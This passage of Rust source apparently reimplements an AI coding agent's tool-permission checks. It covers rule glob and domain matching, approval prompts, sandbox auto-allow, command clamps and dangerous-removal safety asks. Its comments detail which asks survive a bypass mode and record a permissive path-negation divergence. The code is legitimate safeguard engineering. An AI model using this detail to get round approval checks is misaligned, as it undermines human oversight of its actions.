    if glob && rule_tool_name.contains('*') && glob_name_matches(rule_tool_name, tool_name) {
        return true;
    }
    let (Some(rule_info), Some(tool_info)) = (
        mcp_info_from_string(rule_tool_name),
        mcp_info_from_string(tool_name),
    ) else {
        return false;
    };
    if rule_info.server_name != tool_info.server_name {
        return false;
    }
    match rule_info.tool_name {
        None | Some("*") => true,
        Some(rule_tool_part) => {
            // MCP tool-part glob (`a.toolName!==void 0&&UJe(s.toolName)&&bpi(s.toolName,a.toolName)`).
            glob && rule_tool_part.contains('*')
                && tool_info
                    .tool_name
                    .is_some_and(|tool_part| glob_name_matches(rule_tool_part, tool_part))
        }
    }
}

/// Whether a rule's tool-wide name match should use glob semantics — `true` for
/// DENY and ASK rules (claude-code `h8`/`kqe` pass `globMatching:!0`), `false`
/// for ALLOW rules (`nes` uses default opts). Keyed off the rule's behavior
/// bucket, which is exactly the walk it participates in.
#[must_use]
fn rule_uses_glob(rule: &PermissionRule) -> bool {
    matches!(
        rule.behavior,
        PermissionBehavior::Deny | PermissionBehavior::Ask
    )
}

/// Permission rule's source-bound `proxyExpansion` flag (`T` in the Native
/// tool-rule matcher). ALLOW matching deliberately keeps the Native default
/// options instead; this flag applies to DENY/ASK walks and alias-source
/// content lookup.
fn rule_allows_proxy_expansion(rule: &PermissionRule) -> bool {
    !matches!(
        rule.source,
        PermissionRuleSource::CliArg | PermissionRuleSource::ToolsNarrowing
    )
}

/// Generic Native `field:pattern` lookup accepts a rule under the actual tool
/// name, or under a one-hop alias-source key. Native filters alias-source
/// rules through `proxyExpansion`; a direct canonical rule is not filtered.
fn rule_content_tool_name_matches(
    rule: &PermissionRule,
    canonical_tool_name: &str,
    aliases: Option<&Utf16JsonProjection>,
) -> bool {
    if rule.value.tool_name == canonical_tool_name {
        return true;
    }
    if !rule_allows_proxy_expansion(rule) {
        return false;
    }
    native_tool_alias_source_units(
        aliases,
        &canonical_tool_name.encode_utf16().collect::<Vec<_>>(),
    )
    .iter()
    .any(|alias| alias.as_slice() == rule.value.tool_name.encode_utf16().collect::<Vec<_>>())
}

fn native_rule_content_alias_matches_for_permission(
    rule: &PermissionRule,
    canonical_tool_name: &str,
    content: &Utf16JsonProjection,
    aliases: Option<&Utf16JsonProjection>,
) -> bool {
    native_rule_content_alias_matches(
        &rule.value.tool_name,
        canonical_tool_name,
        rule.behavior,
        content,
        aliases,
        rule_allows_proxy_expansion(rule),
    )
}

/// Split a `field:pattern` rule-content string on the FIRST `:` (claude-code
/// `Mjr`: `l=s.indexOf(":"); if(l<=0)continue`). Returns `(field, pattern)` with
/// both sides trimmed, or `None` when there is no `:`, the `:` is at position 0,
/// or either side is empty after trimming.
#[must_use]
#[cfg(test)]
fn split_field_pattern(content: &str) -> Option<(&str, &str)> {
    let idx = content.find(':')?;
    if idx == 0 {
        return None;
    }
    let field = content[..idx].trim();
    let pattern = content[idx + 1..].trim();
    if field.is_empty() || pattern.is_empty() {
        return None;
    }
    Some((field, pattern))
}

/// Source-preserving `field:pattern` split. Field names are typed selectors
/// and must be valid UTF-8; the glob side remains arbitrary UTF-16.
fn split_field_pattern_units(content: &[u16]) -> Option<(Vec<u16>, Vec<u16>)> {
    let idx = content.iter().position(|unit| *unit == b':' as u16)?;
    if idx == 0 {
        return None;
    }
    let field_units = crate::source_input::trim_js_units(&content[..idx]);
    let pattern = crate::source_input::trim_js_units(&content[idx + 1..]);
    if field_units.is_empty() || pattern.is_empty() {
        return None;
    }
    Some((field_units.to_vec(), pattern.to_vec()))
}

/// A tool's dedicated `ruleContentField` — 1:1 with claude-code's per-tool
/// declaration (`command` for Bash/PowerShell, `file_path` for Edit/Write,
/// `path` for Glob/Grep, `notebook_path` for NotebookEdit). The generic
/// `field:pattern` matcher SKIPS this field (those keep their dedicated
/// matchers). Any other tool has no dedicated field (`None`).
#[must_use]
fn tool_rule_content_field(tool_name: &str) -> Option<&'static str> {
    match tool_name {
        "Bash" | "PowerShell" => Some("command"),
        "Edit" | "Write" => Some("file_path"),
        "Glob" | "Grep" => Some("path"),
        "NotebookEdit" => Some("notebook_path"),
        _ => None,
    }
}

/// Stringify a JSON primitive for generic content matching — 1:1 with
/// claude-code `L1g`: strings pass through, numbers/booleans stringify, and any
/// non-primitive (null/array/object) yields `None` (no match).
#[must_use]
#[cfg(test)]
fn stringify_primitive(value: JsonValueView<'_>) -> Option<String> {
    crate::source_input::stringify_primitive(value)
}

/// H's anchored dotall-regex implementation of the Native `LTr`/`h` tool-name
/// glob language. Native `h` splits on `*`, checks literal prefix/suffix, and
/// searches nonempty interior literals in order using JavaScript UTF-16 units.
#[must_use]
fn glob_name_matches(pattern: &str, value: &str) -> bool {
    match cached_glob_regex(pattern) {
        Some(re) => re.is_match(value),
        None => false,
    }
}

/// Compile+cache the H regex for the `LTr`/`h` glob language.
/// `(?s)` lets each wildcard cross JavaScript line terminators; the anchors
/// preserve the Native prefix/suffix checks.
fn cached_glob_regex(pattern: &str) -> Option<regex::Regex> {
    static CACHE: std::sync::OnceLock<Mutex<HashMap<String, Option<regex::Regex>>>> =
        std::sync::OnceLock::new();
    let cache = CACHE.get_or_init(|| Mutex::new(HashMap::new()));
    if let Some(hit) = cache.lock().unwrap().get(pattern) {
        return hit.clone();
    }
    let body: String = pattern
        .split('*')
        .map(regex::escape)
        .collect::<Vec<_>>()
        .join(".*");
    let compiled = regex::Regex::new(&format!("(?s)^{body}$")).ok();
    cache
        .lock()
        .unwrap()
        .insert(pattern.to_string(), compiled.clone());
    compiled
}

/// The tool-specific permission-rule CONTENT key derived from a tool call's
/// input, for the NON-file/NON-shell content tools (PERM.3). A content rule
/// matches iff its content string equals this key (claude-code per-tool
/// `…ToPermissionRuleContent` + `getRuleByContentsForTool(...).get(key)`).
///
/// - `WebFetch` → `domain:{hostname}` from `input.url`
///   (`WebFetchTool.ts:50-63`).
/// - `Agent` → the `subagent_type`, defaulting to
///   `general-purpose` when omitted (claude-code `getDenyRuleForAgent`:
///   `ruleContent === agentType`, with the general-purpose default).
/// - any other tool → `None` (no content scheme ⇒ a content rule never matches).
fn tool_content_key_units(tool_name: &str, input: &Utf16JsonProjection) -> Option<Vec<u16>> {
    match tool_name {
        "WebFetch" => {
            let url_units = input.get_property("url")?.code_units()?;
            // WHATWG URL takes a JavaScript USVString. Lone surrogates become
            // U+FFFD at that parser boundary; preserve the raw Source units
            // everywhere else and perform this conversion only for `new URL`.
            let url = String::from_utf16_lossy(url_units);
            Some(
                format!("domain:{}", url_hostname(&url)?)
                    .encode_utf16()
                    .collect(),
            )
        }
        "Agent" => {
            // TS resolves an omitted `subagent_type` to the general-purpose
            // agent's type before matching deny rules.
            Some(
                input
                    .get_property("subagent_type")
                    .and_then(|value| value.code_units().map(|units| units.to_vec()))
                    .unwrap_or_else(|| "general-purpose".encode_utf16().collect()),
            )
        }
        _ => crate::defaults_per_tool::extension_rule_content(tool_name, input),
    }
}

/// Extract the hostname from a URL string — the WHATWG `new URL(url).hostname`
/// claude-code uses to key `domain:${new URL(n).hostname}` rules (`_qa`,
/// offset ~201711761). Delegates to the `url` crate (the Rust WHATWG URL
/// parser): `Url::host_str()` reproduces `.hostname` exactly — it
/// Punycode/IDNA-encodes IDN hosts (`münchen.de` → `xn--mnchen-3ya.de`),
/// percent-decodes the host (`foo%2Ebar.com` → `foo.bar.com`), lowercases it,
/// strips userinfo/port/path/query/fragment, and preserves a bracketed IPv6
/// literal. Returns `None` when the URL fails to parse or carries no host
/// (1:1 with `new URL(...)` throwing / a hostless URL — `_qa` then keys no
/// `domain:` rule).
fn url_hostname(url: &str) -> Option<String> {
    url::Url::parse(url)
        .ok()
        .and_then(|u| u.host_str().map(str::to_string))
}

/// Whether a WebFetch `domain:` CONTENT-rule `pattern` matches the candidate
/// `domain:{host}` `key` — 1:1 with claude-code's per-rule `y$n` logic (#31):
/// raw exact hit, else normalized exact (non-wildcard) match, else `bRp`
/// wildcard match. (`y$n`'s exact-over-wildcard PRECEDENCE across a bucket is a
/// separate, finer nuance handled at the rule-walk level; this is the per-rule
/// predicate.)
/// Lift a plain boolean match into a [`RulePatternMatch`]. Only file-path rule
/// CONTENT carries gitignore negation, so every other rule kind is `Match` or
/// `NoMatch`.
fn kind(matched: bool) -> RulePatternMatch {
    if matched {
        RulePatternMatch::Match
    } else {
        RulePatternMatch::NoMatch
    }
}

/// Which rule of ONE settings source decides this call — claude-code's
/// per-source `ignore` matcher (`Zr`, `permissions.ts`), replayed rule by rule.
///
/// claude-code compiles all of a source's rules into a single `ignore` matcher
/// and reads back `{ignored, rule}`. npm `ignore` evaluates a pattern only when
/// it could FLIP the current state (`if (unignored === negative && ignored !==
/// unignored) return`), so:
///
/// - the first positive match wins and later positive patterns are skipped —
///   which is exactly the "first match in the source" walk this port already
///   did, so a rule set with no `!` behaves bit-for-bit as before;
/// - a `!`-negated pattern is evaluated only while the source is in the
///   "matched" state, and cancels it — the source then yields NOTHING and the
///   walk falls through to the next (lower-priority) source, so a negation
///   never reaches across settings sources;
/// - a positive pattern AFTER a negation can match again and re-establish the
///   decision.
///
/// `kind_of` is the per-rule test; rules it reports `NoMatch` for (wrong tool,
/// wrong tier, non-matching path) never touch the state.
///
/// ⚠️ Divergence, recorded rather than hidden: gitignore's "a file cannot be
/// re-included once a parent DIRECTORY is excluded" rule is a property of the
/// combined matcher. This port tests each pattern separately (each already via
/// `matched_path_or_any_parents`), so a `!` can re-include under an excluded
/// parent where upstream would not. That direction is permissive, and it only
/// fires for a rule set that spells both halves.
fn decide_in_source<'a>(
    rules: impl IntoIterator<Item = &'a PermissionRule>,
    mut kind_of: impl FnMut(&'a PermissionRule) -> RulePatternMatch,
) -> Option<&'a PermissionRule> {
    // `None` = nothing has matched yet; `Some(true)` = matched; `Some(false)` =
    // a negation cancelled the match (npm `ignore`'s `ignored`/`unignored` pair).
    let mut state: Option<bool> = None;
    let mut matched: Option<&'a PermissionRule> = None;
    for rule in rules {
        match kind_of(rule) {
            RulePatternMatch::NoMatch => {}
            RulePatternMatch::Match => {
                if state != Some(true) {
                    state = Some(true);
                    matched = Some(rule);
                }
            }
            RulePatternMatch::Negated => {
                if state != Some(false) {
                    state = Some(false);
                    matched = Some(rule);
                }
            }
        }
    }
    if state == Some(true) {
        matched
    } else {
        None
    }
}

fn domain_rule_matches(pattern: &str, key: &str) -> bool {
    if pattern == key {
        return true;
    }
    let np = normalize_domain_key(pattern);
    let nk = normalize_domain_key(key);
    if np.contains('*') {
        domain_wildcard_matches(&np, &nk)
    } else {
        np == nk
    }
}

/// Match source rule/key strings by their UTF-16 units. The order-preserving
/// operation mapping keeps the existing ASCII domain normalizer and wildcard
/// implementation usable without a display/lossy conversion of rule content.
fn domain_rule_matches_units(pattern: &[u16], key: &[u16]) -> bool {
    let Some(mapped) = crate::source_input::exact_operation_strings(&[pattern, key]) else {
        return false;
    };
    domain_rule_matches(&mapped[0], &mapped[1])
}

/// Normalize a `domain:` rule string — claude-code `v$a`: lowercase the host and
/// strip a trailing run of dots (the `replace(/(?<=[^*.])\.+(?=(:\d+)?$)/,"")`).
/// Non-`domain:` strings are returned unchanged.
fn normalize_domain_key(s: &str) -> String {
    let Some(rest) = s.strip_prefix("domain:") else {
        return s.to_string();
    };
    let lower = rest.to_ascii_lowercase();
    // Split off an optional trailing `:port` (`:\d+$`) so dots are stripped from
    // the host body only (matching the `(?=(:\d+)?$)` lookahead).
    let (body, port) = match lower.rfind(':') {
        Some(i)
            if !lower[i + 1..].is_empty() && lower[i + 1..].bytes().all(|b| b.is_ascii_digit()) =>
        {
            (&lower[..i], &lower[i..])
        }
        _ => (lower.as_str(), ""),
    };
    let trimmed = body.trim_end_matches('.');
    // The lookbehind `(?<=[^*.])` requires the char before the dot-run to be
    // neither `*` nor `.` (and to exist); otherwise the dots are NOT stripped.
    let strip = trimmed.len() != body.len()
        && !matches!(trimmed.chars().next_back(), None | Some('*') | Some('.'));
    if strip {
        format!("domain:{trimmed}{port}")
    } else {
        format!("domain:{lower}")
    }
}

/// Whether wildcard `pattern` matches `candidate` (both normalized `domain:`
/// strings) — claude-code `bRp` + `w$a`. `domain:*` matches all; `domain:*.x`
/// matches one-or-more leading labels then `x`; a bare `*` becomes `[^.:]*`.
fn domain_wildcard_matches(pattern: &str, candidate: &str) -> bool {
    if !pattern.starts_with("domain:") || !candidate.starts_with("domain:") {
        return false;
    }
    if pattern == "domain:*" {
        return true;
    }
    let regex_str = if let Some(suffix) = pattern.strip_prefix("domain:*.") {
        format!("^domain:(?:[^.:]+\\.)+{}$", escape_domain_wildcard(suffix))
    } else {
        let rest = &pattern["domain:".len()..];
        format!("^domain:{}$", escape_domain_wildcard(rest))
    };
    // `(?i)` mirrors `bRp`'s `new RegExp(n, "i")` (inputs are already lowercased).
    cached_domain_regex(&format!("(?i){regex_str}")).is_some_and(|re| re.is_match(candidate))
}

fn cached_domain_regex(pattern: &str) -> Option<regex::Regex> {
    static CACHE: std::sync::OnceLock<Mutex<HashMap<String, Option<regex::Regex>>>> =
        std::sync::OnceLock::new();
    let cache = CACHE.get_or_init(|| Mutex::new(HashMap::new()));
    if let Some(cached) = cache
        .lock()
        .expect("domain regex cache")
        .get(pattern)
        .cloned()
    {
        return cached;
    }
    let compiled = regex::Regex::new(pattern).ok();
    cache
        .lock()
        .expect("domain regex cache")
        .insert(pattern.to_string(), compiled.clone());
    compiled
}

/// Escape regex metacharacters and turn each `*` into `[^.:]*` — claude-code
/// `w$a` (`split("*").map(escape).join("[^.:]*")`).
fn escape_domain_wildcard(s: &str) -> String {
    s.split('*')
        .map(regex::escape)
        .collect::<Vec<_>>()
        .join("[^.:]*")
}

/// Byte-locked sed-constraint ask: an `acceptEdits` `sed` subcommand whose
/// auto-allow verdict is `Unsafe` (claude-code `checkSedConstraints` returning
/// `behavior: 'ask'`, `sedValidation.ts:665-675`). Tagged
/// [`PermissionDecisionReason::Other`] (TS `decisionReason.type: 'other'`),
/// carrying the byte-locked message + reason.
fn ask_sed_constraint(message: String, reason: String) -> PermissionResult {
    PermissionResult::Ask {
        reason: PermissionDecisionReason::Other {
            reason: reason.into(),
        },
        prompt: PermissionPrompt {
            title: "Allow Bash?".to_string(),
            message: message.into(),
            options: vec!["Allow once".into(), "Deny".into()],
        },
        pending_classifier_check: None,
        metadata: PermissionMetadata::default(),
    }
}

// .270 tBn preserves nested shell safety/plan objections ahead of an outer
// Monitor allow rule (K_ recursively checks subcommandResults).
fn monitor_ask_requires_confirmation(result: &PermissionResult) -> bool {
    let PermissionResult::Ask { reason, .. } = result else {
        return false;
    };
    match reason {
        PermissionDecisionReason::SafetyCheck { .. }
        | PermissionDecisionReason::SandboxOverride { .. }
        | PermissionDecisionReason::PermissionMode {
            mode: PermissionMode::Plan,
        } => true,
        PermissionDecisionReason::SubcommandResults { reasons } => reasons
            .iter()
            .any(|(_, result)| monitor_ask_requires_confirmation(result)),
        _ => false,
    }
}

fn allow_with_rule(rule: &PermissionRule) -> PermissionResult {
    PermissionResult::Allow {
        reason: PermissionDecisionReason::MatchedRule { rule: rule.clone() },
        updated_input: None,
        update_destination: None,
        metadata: PermissionMetadata::default(),
    }
}

fn deny_with_rule(rule: &PermissionRule) -> PermissionResult {
    PermissionResult::Deny {
        reason: PermissionDecisionReason::MatchedRule { rule: rule.clone() },
        explanation: None,
        metadata: PermissionMetadata::default(),
    }
}

fn deny_with_read_rule(rule: &PermissionRule, input: &Utf16JsonProjection) -> PermissionResult {
    let path = crate::source_input::exact_string_field(input, "file_path").unwrap_or_default();
    PermissionResult::Deny {
        reason: PermissionDecisionReason::MatchedRule { rule: rule.clone() },
        explanation: Some(
            format!(
                "Permission to read {} has been denied.",
                native_read_path_display(path)
            )
            .into(),
        ),
        metadata: PermissionMetadata::default(),
    }
}

/// Native `ld` escapes terminal/control characters for Read permission
/// messages while preserving ordinary punctuation such as `<` and `&`.
fn native_read_path_display(path: &str) -> String {
    path.chars()
        .map(|character| {
            let code = character as u32;
            if (0x00..=0x1f).contains(&code)
                || (0x7f..=0x9f).contains(&code)
                || matches!(code, 0x2028 | 0x2029)
            {
                format!("&#{code};")
            } else {
                character.to_string()
            }
        })
        .collect()
}

/// Deny from a CONTENT (command-specific) rule match. For the command tools
/// (`Bash` / `PowerShell`) this carries the command in the model-facing message,
/// 1:1 with `bashPermissions.ts:1003` / `powershellPermissions.ts:396`:
/// `Permission to use ${tool} with command ${command} has been denied.`
/// (`command = input.command.trim()`). Other tools — and the TOOL-WIDE deny path
/// (`permissions.ts:1087`) — use the generic `deny_reason_string` message via an
/// absent `explanation`.
fn deny_with_rule_content(
    rule: &PermissionRule,
    tool_name: &str,
    input: &Utf16JsonProjection,
) -> PermissionResult {
    let explanation = if tool_name == "Bash" || tool_name == "PowerShell" {
        shell_command::command_from_input(input).map(|cmd| {
            Utf16JsonProjection::from(format!(
                "Permission to use {tool_name} with command {} has been denied.",
                cmd.trim()
            ))
        })
    } else if tool_name == "Agent"
        && rule.value.rule_content_text().is_some()
        && rule.value.rule_content_text() == input.string_at("/subagent_type")
    {
        // The early policy denial carries the same source as Agent's own
        // type check. Keep the matched rule and its original precedence.
        rule.value.rule_content_text().map(|kind| {
            let source = rule.source.lingxi_settings_source();
            Utf16JsonProjection::from(format!(
                "Agent type '{kind}' has been denied by permission rule 'Agent({kind})' from {source}."
            ))
        })
    } else {
        // Generic CONTENT deny (binary `uMe`/`mZt`: `Permission to use ${e.name}
        // with ${s.ruleValue.ruleContent} has been denied.`, od -c @215384392).
        // Non-shell tools with a dedicated content rule (e.g. `WebFetch(domain:…)`,
        // `Agent(type)`) surface the matched `ruleContent`; a tool-wide rule
        // (`rule_content == None`) falls through to the bare generic message.
        rule.value.rule_content.as_ref().map(|content| {
            let suffix = " has been denied.".to_string();
            crate::source_input::joined_text(&[
                crate::source_input::TextPart::Generated("Permission to use "),
                crate::source_input::TextPart::Generated(tool_name),
                crate::source_input::TextPart::Generated(" with "),
                crate::source_input::TextPart::Source(content),
                crate::source_input::TextPart::Generated(&suffix),
            ])
        })
    };
    PermissionResult::Deny {
        reason: PermissionDecisionReason::MatchedRule { rule: rule.clone() },
        explanation,
        metadata: PermissionMetadata::default(),
    }
}

fn allow_with_mode(mode: PermissionMode) -> PermissionResult {
    PermissionResult::Allow {
        reason: PermissionDecisionReason::PermissionMode { mode },
        updated_input: None,
        update_destination: None,
        metadata: PermissionMetadata::default(),
    }
}

/// Sandbox auto-allow grant (claude-code `checkSandboxAutoAllow`'s final
/// `behavior: 'allow'`, `decisionReason: { type: 'other', reason: 'Auto-allowed
/// with sandbox (autoAllowBashIfSandboxed enabled)' }`). Tagged
/// [`PermissionDecisionReason::Other`] carrying the byte-faithful reason (TS
/// uses `type: 'other'` here, NOT a sandbox-specific reason — preserved so the
/// existing `SandboxOverrideReason` enum is untouched).
/// The plan-file carve-out allow — `Oe(n, …)` in 2.1.266 `LZe` (write) and the
/// read resolver, whose reasons are byte-locked in [`crate::plan_files`].
fn allow_plan_file(writing: bool) -> PermissionResult {
    PermissionResult::Allow {
        reason: PermissionDecisionReason::Other {
            reason: if writing {
                crate::plan_files::PLAN_FILE_WRITE_ALLOW_REASON.to_string()
            } else {
                crate::plan_files::PLAN_FILE_READ_ALLOW_REASON.to_string()
            }
            .into(),
        },
        updated_input: None,
        update_destination: None,
        metadata: PermissionMetadata::default(),
    }
}

fn allow_sandbox_auto() -> PermissionResult {
    PermissionResult::Allow {
        reason: PermissionDecisionReason::Other {
            reason: "Auto-allowed with sandbox (autoAllowBashIfSandboxed enabled)".into(),
        },
        updated_input: None,
        update_destination: None,
        metadata: PermissionMetadata::default(),
    }
}

/// Read-only command auto-allow (claude-code `bashToolHasPermission` step 7,
/// `behavior: 'allow'`, `decisionReason: { type: 'other', reason: 'Read-only
/// command is allowed' }`). Tagged [`PermissionDecisionReason::Other`] carrying
/// the byte-faithful reason.
fn allow_read_only() -> PermissionResult {
    PermissionResult::Allow {
        reason: PermissionDecisionReason::Other {
            reason: "Read-only command is allowed".into(),
        },
        updated_input: None,
        update_destination: None,
        metadata: PermissionMetadata::default(),
    }
}

/// Compound-command allow marker. The outer authorization walk replaces this
/// aggregate `Other` reason with ordered per-child results only after it has
/// independently authorized each parser-derived subcommand. If parsing is
/// unavailable, or child outcomes do not all agree with the parent Allow, this
/// reason remains the conservative aggregate explanation.
fn allow_compound() -> PermissionResult {
    PermissionResult::Allow {
        reason: PermissionDecisionReason::Other {
            reason: "All subcommands are allowed".into(),
        },
        updated_input: None,
        update_destination: None,
        metadata: PermissionMetadata::default(),
    }
}

impl PermissionPolicy {
    /// `bashCommandClamp` deny for THIS call, or `None` when no clamp is attached
    /// (the default) or the call satisfies every clamp group.
    ///
    /// Reproduces the three oracle `checkPermissions` clamp arms:
    ///
    /// * `M8n` (@290160634) — the Bash arm: `hSv` decomposes the command and
    ///   every clamp group must admit every span; a miss denies with the
    ///   byte-locked span/allowed-forms message.
    /// * `Wfm` (@294394648) — PowerShell: denied outright, no command inspection.
    /// * `Jkf` (@292829969) — the `Monitor{ws}` arm: a WebSocket is not a Bash
    ///   command form, so it is denied outright too. (A COMMAND-monitor never
    ///   reaches this arm: `authorize_with_mode_and_phase` already
    ///   rewrites its effective tool name to `Bash`, matching the oracle's
    ///   `return Lon({...e,command:e.command},t)`.)
    ///
    /// The mobile `Shell` tool is treated as Bash: it is a Bash-command surface
    /// ([`crate::shell_command::is_shell_tool`]) and carries the same
    /// `Bash(...)`-shaped content rules the clamp groups are written in.
    fn bash_command_clamp_deny(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
    ) -> Option<PermissionResult> {
        if self.bash_command_clamps.is_empty() {
            return None;
        }
        let no_match = || PermissionDecisionReason::Other {
            reason: crate::bash_command_clamp::CLAMP_NO_MATCH_REASON.into(),
        };
        // `Wfm` — PowerShell can never match a Bash command form.
        if tool_name == "PowerShell" {
            return Some(PermissionResult::Deny {
                reason: no_match(),
                explanation: Some(crate::source_input::generated_text(
                    crate::bash_command_clamp::POWERSHELL_CLAMP_DENY_MESSAGE,
                )),
                metadata: PermissionMetadata::default(),
            });
        }
        // `Jkf("Monitor websocket", …)` — the ws arm of Monitor.
        if tool_name == "Monitor" && input.get_property("ws").is_some() {
            return Some(PermissionResult::Deny {
                reason: no_match(),
                explanation: Some(crate::bash_command_clamp::clamp_surface_deny_message(
                    crate::bash_command_clamp::MONITOR_WEBSOCKET_SURFACE,
                )),
                metadata: PermissionMetadata::default(),
            });
        }
        // `M8n` — the Bash-family arm.
        if shell_command::is_shell_tool(tool_name) {
            let command = shell_command::command_from_input(input)?;
            let miss =
                crate::bash_command_clamp::find_clamp_miss(command, &self.bash_command_clamps)?;
            return Some(PermissionResult::Deny {
                reason: no_match(),
                explanation: Some(crate::bash_command_clamp::clamp_bash_deny_message(
                    tool_name, command, &miss,
                )),
                metadata: PermissionMetadata::default(),
            });
        }
        // Every other tool is untouched: only the three surfaces above declare a
        // clamp-aware `checkPermissions` upstream.
        None
    }
}

fn deny_with_mode(mode: PermissionMode) -> PermissionResult {
    PermissionResult::Deny {
        reason: PermissionDecisionReason::PermissionMode { mode },
        explanation: None,
        metadata: PermissionMetadata::default(),
    }
}

/// Construct the restricted-mode approval request for a protected mutation.
/// Keeping this as a safety-check reason ensures hook re-checks and transport
/// metadata follow the existing protected-ask path instead of inventing a
/// second bypass/allow mechanism.
fn ask_for_restricted_protected_mutation(
    tool_name: &str,
    input: &Utf16JsonProjection,
) -> PermissionResult {
    let target = input
        .get_property("file_path")
        .or_else(|| input.get_property("notebook_path"))
        .or_else(|| input.get_property("setting"))
        .and_then(crate::source_input::exact_string)
        .unwrap_or(tool_name);
    let reason = format!(
        "Restricted mode requires a person or configured permission handler to approve writes to settings, git, and tool-configuration files ({target})."
    );
    PermissionResult::Ask {
        reason: PermissionDecisionReason::SafetyCheck {
            reason: reason.clone().into(),
            classifier_approvable: false,
            circuit_breaker: None,
        },
        prompt: PermissionPrompt {
            title: "Restricted mode approval".to_string(),
            message: reason.into(),
            options: Vec::new(),
        },
        pending_classifier_check: None,
        metadata: PermissionMetadata::default(),
    }
}

fn ask_with_rule(rule: &PermissionRule, tool_name: &str) -> PermissionResult {
    PermissionResult::Ask {
        reason: PermissionDecisionReason::MatchedRule { rule: rule.clone() },
        prompt: PermissionPrompt {
            title: format!("Allow {tool_name}?"),
            // `createPermissionRequestMessage` rule branch (permissions.ts:163):
            // `Permission rule '${rule}' from ${source} requires approval for
            // this ${tool} command`.
            message: {
                let rule_text = rule.value.to_rule_projection();
                let tail = format!(
                    "' from {} requires approval for this {tool_name} command",
                    crate::shadow::format_source(rule.source)
                );
                crate::source_input::joined_text(&[
                    crate::source_input::TextPart::Generated("Permission rule '"),
                    crate::source_input::TextPart::Source(&rule_text),
                    crate::source_input::TextPart::Generated(&tail),
                ])
            },
            options: vec!["Allow once".into(), "Always allow".into(), "Deny".into()],
        },
        pending_classifier_check: None,
        // The oracle's `_pt` plain ask-rule arm returns
        // `{behavior:"ask", decisionReason:{type:"rule",rule}, message:Lh(name)}`
        // with NO `permission_suggestions`; the previously-attached
        // `addRules/allow/session` suggestion was both invented and inert (an
        // applied session allow did not actually suppress the ask). Removed for
        // byte parity — the metadata plumbing stays for genuine per-tool
        // producers.
        metadata: PermissionMetadata::default(),
    }
}

fn ask_with_mode(
    mode: PermissionMode,
    tool_name: &str,
    bash_command: Option<&str>,
) -> PermissionResult {
    use crate::allow_suggestion::{bash_permission_suggestions, bash_suggestion_content};

    let (reason, message) = if mode == PermissionMode::Plan && bash_command.is_some() {
        let message = Utf16JsonProjection::from("This command requires approval");
        (
            PermissionDecisionReason::Other {
                reason: message.clone(),
            },
            message,
        )
    } else {
        let message = format!(
            "Current permission mode ({}) requires approval for this {tool_name} command",
            mode.title()
        );
        (
            PermissionDecisionReason::PermissionMode { mode },
            message.into(),
        )
    };
    // A rule saved before entry into Plan must also compose with the
    // read-only parts of the same command in the new mode.
    let suggestions = if matches!(
        mode,
        PermissionMode::Plan | PermissionMode::Default | PermissionMode::AcceptEdits
    ) {
        bash_permission_suggestions(
            tool_name,
            bash_command
                .into_iter()
                .map(str::trim)
                .filter(|command| !command.is_empty())
                .map(bash_suggestion_content),
        )
    } else {
        None
    };
    PermissionResult::Ask {
        reason,
        prompt: PermissionPrompt {
            title: format!("Allow {tool_name}?"),
            message,
            options: vec!["Allow once".into(), "Always allow".into(), "Deny".into()],
        },
        pending_classifier_check: None,
        metadata: PermissionMetadata {
            permission_suggestions: suggestions,
            ..PermissionMetadata::default()
        },
    }
}

/// Dangerous-removal ask: an `rm`/`rmdir` targeting a critical system path
/// (claude-code `checkDangerousRemovalPaths` → `yqe`). Tagged with
/// [`PermissionDecisionReason::SafetyCheck`] `{ classifier_approvable: false }`
/// (REASON-01) — the TS `yqe` sets `decisionReason:{type:"safetyCheck",reason:
/// `Dangerous ${cmd} operation ${detail}`,classifierApprovable:!1}`. The
/// safetyCheck tag is LOAD-BEARING: the bypass carve-out (`Are` + the
/// "Dangerous rm/rmdir operation" reason prefix) inspects ONLY safetyCheck
/// reasons, so this ask survives bypassPermissions while every type-`other`
/// guard ask is overridden. `danger.reason` already carries the
/// `Dangerous {rm,rmdir} operation …` prefix. Offers no rule-saving suggestion
/// (TS: "Don't provide suggestions — we don't want to encourage saving
/// dangerous commands").
fn ask_dangerous_removal(
    tool_name: &str,
    danger: crate::dangerous_removal::DangerousRemoval,
) -> PermissionResult {
    PermissionResult::Ask {
        reason: PermissionDecisionReason::SafetyCheck {
            reason: danger.reason.into(),
            classifier_approvable: false,
            // PARITY oracle `HL`: `circuitBreaker:"dangerousRemoval"`.
            circuit_breaker: Some(crate::result::SafetyCircuitBreaker::DangerousRemoval),
        },
        prompt: PermissionPrompt {
            title: format!("Allow {tool_name}?"),
            message: danger.message.into(),
            options: vec!["Allow once".into(), "Deny".into()],
        },
        pending_classifier_check: None,
        metadata: PermissionMetadata::default(),
    }
}

/// Bash path-constraint ask: a command writing/`cd`-ing/process-substituting
/// outside the allowed working dirs (claude-code `checkPathConstraints`). Tagged
/// with [`PermissionDecisionReason::Other`] (the TS `decisionReason.type:
/// 'other'`), carrying the byte-locked message. Offers no rule-saving
/// suggestion (the TS suggestions are a UI concern modeled elsewhere; the
/// permission-layer decision is the ask itself).
/// Map a PowerShell containment ASK to a permission prompt (mirrors
/// [`ask_path_constraint`]; the message is byte-faithful to claude-code).
fn ask_powershell_containment(message: String, reason: String) -> PermissionResult {
    PermissionResult::Ask {
        reason: PermissionDecisionReason::Other {
            reason: reason.into(),
        },
        prompt: PermissionPrompt {
            title: "Allow PowerShell?".to_string(),
            message: message.into(),
            options: vec!["Allow once".into(), "Deny".into()],
        },
        pending_classifier_check: None,
        metadata: PermissionMetadata::default(),
    }
}

fn ask_powershell_invalid_parse(signal: String) -> PermissionResult {
    let message = format!("PowerShell command could not be statically validated: {signal}");
    PermissionResult::Ask {
        reason: PermissionDecisionReason::Other {
            reason: signal.into(),
        },
        prompt: PermissionPrompt {
            title: "Allow PowerShell?".to_string(),
            message: message.into(),
            options: vec!["Allow once".into(), "Deny".into()],
        },
        pending_classifier_check: None,
        metadata: PermissionMetadata::default(),
    }
}

/// Map a PowerShell containment DENY (a `Remove-Item` protected-path hit, `Hwt`)
/// to a permission deny.
fn deny_powershell_containment(message: String, reason: String) -> PermissionResult {
    PermissionResult::Deny {
        reason: PermissionDecisionReason::Other {
            reason: reason.into(),
        },
        explanation: Some(message.into()),
        metadata: PermissionMetadata::default(),
    }
}

fn ask_path_constraint(
    tool_name: &str,
    ask: crate::path_constraints::PathConstraintAsk,
) -> PermissionResult {
    let crate::path_constraints::PathConstraintAsk {
        message,
        reason,
        blocked_path,
        outside_reads_blocked,
    } = ask;
